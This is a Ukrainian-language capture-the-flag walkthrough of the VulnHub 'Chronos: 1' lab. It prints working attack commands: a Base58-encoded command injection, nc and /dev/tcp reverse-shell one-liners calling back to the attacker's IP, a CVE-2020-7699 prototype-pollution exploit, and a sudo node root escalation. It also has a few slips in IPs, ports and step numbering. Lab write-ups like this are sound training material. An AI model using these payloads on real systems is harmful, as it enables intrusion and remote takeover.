# Проходження CTF Chronos

В цьому документі наведено розгорнуте пояснення до завдання **Capture the Flag (CTF)** під назвою **"Chronos: 1"**, опубліковане на сайті **[VulnHub](https://www.vulnhub.com/entry/chronos-1,735/)**. Рівень складності цього CTF **СЕРЕДНІЙ**, а мета - отримати **root-доступ** до цільової машини та прочитати фінальний флаг.

---

## Розбір CTF крок за кроком
### Крок 1: Виявлення IP-адреси та сканування портів

```bash
sudo netdiscover -r 192.168.56.0/24
```
*Примітка: IP-адреси атакуючої та цільової машин можуть відрізнятися залежно від вашої мережевої конфігурації.*

**Результат**: Виявлено цільову машину з IP-адресою **192.168.56.110**.

### Крок 2: Сканування відкритих портів та доступних сервісів

```bash
sudo nmap -sV 192.168.56.110
```

**Результат сканування**:

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
80/tcp   open  http    Apache httpd 2.4.29 ((Ubuntu))
8000/tcp open  http    Node.js Express framework
```

---

### Крок 3: Дослідження веб-додатку на порту 80

Відкриваємо у браузері адресу **http://1192.168.56.110/** та бачимо веб-сторінку з назвою "Chronos".

1. Налаштовуємо браузер на використання проксі Burp Suite
2. Перехоплюємо запит до `http://192.168.56.110`

Бачимо в значенні заголову Host: **chronos.local**
Додамо в /etc/hosts:

```sh
#cat /etc/hosts
192.168.56.110 chronos.local
```
**Результат:**

Бачимо поточний день і час:

![web page on port 80](/AC-Chronos/src/80.png)

При перегляді **вихідного коду сторінки** (View Page Source) знаходимо підозрілий JavaScript-код, який виконує запит до серверу:

![source js](/AC-Chronos/src/useragent.png)

```
http://chronos.local:8000/date?format=4ugYDuAkScCG5gMcZjEN3mALyG1dD5ZYsiCfWvQ2w9anYGyL
'User-Agent': 'Chronos'
```

**Важливі деталі**:

- Запит йде на **порт 8000** (Node.js сервіс)
- Параметр `format` містить незрозумілий рядок: `4ugYDuAkScCG5gMcZjEN3mALyG1dD5ZYsiCfWvQ2w9anYGyL`
- Заголовок `User-Agent` має значення **"Chronos"**

---

### Крок 4: Аналіз запиту та маніпуляція User-Agent

Спробуємо звернутися до URL через Burp Suite Repeater, попередньо змінивши метод OPTIONS на GET:

**Результат**: 

Отримуємо відповідь **"Permission Denied"**.

![web page on port 8000](/AC-Chronos/src/permdeniedburp.png)

Це означає, що сервер перевіряє заголовок **User-Agent**. Використаємо **Burp Suite** для перехоплення та модифікації запиту:

1. Змінюємо заголовок `User-Agent` на значення **"Chronos"**
2. Відправляємо модифікований запит

**Результат**: Отримуємо відповідь з поточною датою та часом:

![web page on port 8000](/AC-Chronos/src/datetime.png)

---

### Крок 5: Виявлення Command Injection через декодування Base58

Незрозумілий параметр `4ugYDuAkScCG5gMcZjEN3mALyG1dD5ZYsiCfWvQ2w9anYGyL` виглядає як закодований рядок. Використовуючи [CyberChef](https://gchq.github.io/CyberChef/) для декодування, виявляємо, що це **Base58**-кодування:

**Декодований результат**:

```
'+Today is %A, %B %d, %Y %H:%M:%S.'
```

Це формат команди `date` у Linux! Спробуємо виконати **Command Injection**, додавши команду `id`:

**Payload**:

```bash
'+Today is %A, %B %d, %Y %H:%M:%S.';id
```

Кодуємо цей рядок у **Base58**:

```
6o4pVfNt5u68hvKNrAyNuyr7at25Ddm18CEZm8JmX2GYysMajg6f
```

Відправляємо запит через командний рядок:

```sh
curl -s "http://192.168.56.110:8000/date?format=6o4pVfNt5u68hvKNrAyNuyr7at25Ddm18CEZm8JmX2GYysMajg6f" -H "User-Agent: Chronos" 
```

**Результат**: У відповіді отримуємо вивід команди `id`:

```
Something went wrong
```

Подібне отримуємо і від інших **test-data**, переведених у Base58:

```text
'+Today is %A, %B %d, %Y %H:%M:%S.';id,
'+Today is %A, %B %d, %Y %H:%M:%S.'|id,
'+Today is %A, %B %d, %Y %H:%M:%S.'`id`,
'+Today is %A, %B %d, %Y %H:%M:%S.' && id
```
Бекенд, судячи з усього, написаний так, що очікує обробити лише вивід команди date (конкретний, передбачуваний формат рядка) і вставити його в HTML-відповідь. Коли замість цього виконується щось зовсім інше (id, whoami) — їхній вивід має іншу структуру/формат, і код, який намагається "загорнути" цей вивід у відповідь, падає з помилкою (можливо, через неочікуваний формат даних, кодування, чи просто логічну помилку в обробці). Express ловить цю помилку в try/catch і повертає generic "Something went wrong" — навіть якщо сама команда на сервері виконалась успішно.

Тобто id міг виконуватись щоразу — просто результат губився десь між виконанням команди і спробою сформувати HTTP-відповідь.
Тому наступним кроком було вирішено спробувати безпосередньо reverse shell оскільки відповідь буде йти через окреме TCP-з'єднання напряму до нашого listener'а.

---

### Крок 6: Отримання Reverse Shell

На атакуючій машині запускаємо **netcat listener**:

```bash
sudo nc -lvnp 4444
```

Знайдемо **reverse shell** на веб-ресурсі [swisskyrepo.github.io](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/#netcat-openbsd)

Створюємо payload для отримання reverse shell:

```bash
+;rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 192.168.56.108 4444 >/tmp/f
```
Кодуємо payload у **Base58**:

```
EcB9cZgbzTtgaQW76vMz2e7qSJQB79hjmYdH6T59wWFymhzEUT9YN34QczSsQrzatGs96pHBtbEciHop7shzJTJGmgXGLPmf8opNHNNEceKZtymRxshw
```
Відправляємо curl - запит

```bash
curl -s "http://192.168.56.110:8000/date?format=EcB9cZgbzTtgaQW76vMz2e7qSJQB79hjmYdH6T59wWFymhzEUT9YN34QczSsQrzatGs96pHBtbEciHop7shzJTJGmgXGLPmf8opNHNNEceKZtymRxshw" -H "User-Agent: Chronos"
```

**Результат**: У терміналі з netcat отримуємо **reverse shell**!

![www-data access](/AC-Chronos/src/www-data.png)

```bash
$ pwd
/opt/chronos
```

---

### Крок 7: Дослідження файлової системи та виявлення вразливості

Після отримання доступу досліджуємо файлову систему:

```bash
$ ls -la /opt/
chronos
chronos-v2
```

Виявляємо директорію `/opt/chronos-v2/backend/`. Переглядаємо файл `package.json`:

```bash
$ cat /opt/chronos-v2/backend/package.json
```

![package.json](/AC-Chronos/src/packagejson.png)

Команда ```Searchsploit express-fileupload``` не дала результатів тож шукаємо на веб ресурсах можливі вразливості:

```text
express-fileupload версії 1.1.7-alpha.3
```

**Важливе виявлення**: Виявлено модуль **express-fileupload версії 1.1.7-alpha.3**, який має критичну вразливість:

- **CVE-2020-7699** — Remote Code Execution через Prototype Pollution

![CVE](/AC-Chronos/src/cve.png)

Нижче знаходимо сам exploit:

![CVE](/AC-Chronos/src/revshellsource.png)

---

### Крок 8: Ескалація привілеїв через CVE-2020-7699

На атакуючій машині запускаємо новий **netcat listener** на іншому порту:

```bash
sudo ncat -lvnp 4443
```

У поточному reverse shell (порт 8020) виконуємо експлойт для **CVE-2020-7699**:

```bash
python3 -c "import requests; cmd='bash -c \"bash -i >& /dev/tcp/192.168.56.108/4443 0>&1\"'; requests.post('http://127.0.0.1:8080', files={'__proto__.outputFunctionName': (None, f\"x;process.mainModule.require('child_process').exec('{cmd}');x\")}); requests.get('http://127.0.0.1:8080')"
```

**Результат**: У новому терміналі (порт 443) отримуємо shell з підвищеними привілеями!

![imera](/AC-Chronos/src/imera.png)

Знаходимо домашній директорії файл **user.txt**:
```sh
cd /home/imera
cat user.txt
```
Декодуємо  з Base64:
```sh
echo 'byBjaHJvbm9zIHBlcm5hZWkgZmlsZSBtb3UK' | base64 -d
```

![user.txt decoded](/AC-Chronos/src/usertxtdecode.png)

**Результат:**
```text
o chronos pernaei file mou
```

---

### Крок 8: Вихід з обмеженого середовища та отримання root
Виконуємо ```sudo -l```, щоб перевірити, чи є в поточного користувача (www-data) дозволені sudo-правила без пароля:

![imera](/AC-Chronos/src/sudoL.png)

Виявлено, що користувач має право запускати **/usr/local/bin/npm** та **/usr/local/bin/node** від імені будь-якого користувача (включно з root) без введення пароля, без жодних обмежень на аргументи

Переходимо на вебресурс [GTFOBINS](https://gtfobins.org/gtfobins/node/#reverse-shell)
Знаходимо **node**:

![gtfobins](/AC-Chronos/src/gtfobins.png)

Створюємо повноцінну інтерактивну оболонку:

```bash
sudo node -e 'require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'
```

Тепер отримуємо доступ з правами **root**:

![privelege escalation](/AC-Chronos/src/node.png)

```bash
# whoami
root
```

---

### Крок 9: Читання фінального флагу

Переходимо до директорії `/root/` та читаємо фінальний флаг:

![root.txt](/AC-Chronos/src/root.png)

```bash
# cat /root/root.txt
YXBvcHNlIHNpb3BpIG1hemV1b3VtZSBvbmVpcmEK
```

Декодуємо флаг з **Base64**:

```bash
# echo "YXBvcHNlIHNpb3BpIG1hemV1b3VtZSBvbmVpcmEK" | base64 -d
```

![root.txt decoded](/AC-Chronos/src/rootdecode.png)

**Результат**:
```text
apopse siopi mazeuoume oneira
```

**Фінальний флаг отримано! CTF завершено!**

---

## **Висновок**

**Що було зроблено?**

✔️ Виявлено IP-адресу цільової машини та проскановано порти  
✔️ Досліджено веб-додаток та виявлено підозрілий запит  
✔️ Проведено маніпуляцію User-Agent для обходу перевірки  
✔️ Виявлено та використано Command Injection через Base58-декодування  
✔️ Отримано Reverse Shell з правами www-data  
✔️ Досліджено файлову систему та виявлено вразливий модуль express-fileupload  
✔️ Використано експлойт для CVE-2020-7699 (Prototype Pollution)  
✔️ Отримано root-доступ та прочитано фінальний флаг